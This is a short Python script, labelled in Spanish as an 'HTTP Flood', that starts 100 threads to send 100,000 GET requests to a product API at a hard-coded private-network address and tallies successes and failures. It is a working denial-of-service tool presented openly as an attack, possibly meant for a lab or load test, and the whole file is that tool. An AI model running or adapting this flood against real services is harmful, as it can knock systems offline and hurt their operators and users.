import requests
import threading
import time

TARGET_URL = "http://192.168.110.41:8080/api/products"

REQUESTS_PER_THREAD = 1000
THREADS = 100

success = 0
failed = 0

lock = threading.Lock()

def attack():
    global success, failed

    for _ in range(REQUESTS_PER_THREAD):
        try:
            response = requests.get(TARGET_URL, timeout=3)

            with lock:
                if response.status_code == 200:
                    success += 1
                else:
                    failed += 1

        except Exception:
            with lock:
                failed += 1

def main():
    start = time.time()

    threads = []

    print(f"[+] Iniciando HTTP Flood")
    print(f"[+] Threads: {THREADS}")
    print(f"[+] Requests por thread: {REQUESTS_PER_THREAD}")

    for _ in range(THREADS):
        t = threading.Thread(target=attack)
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

    end = time.time()

    print("\n===== RESULTADOS =====")
    print(f"Requests exitosas: {success}")
    print(f"Requests fallidas: {failed}")
    print(f"Tiempo total: {end - start:.2f} segundos")

if __name__ == "__main__":
    main()
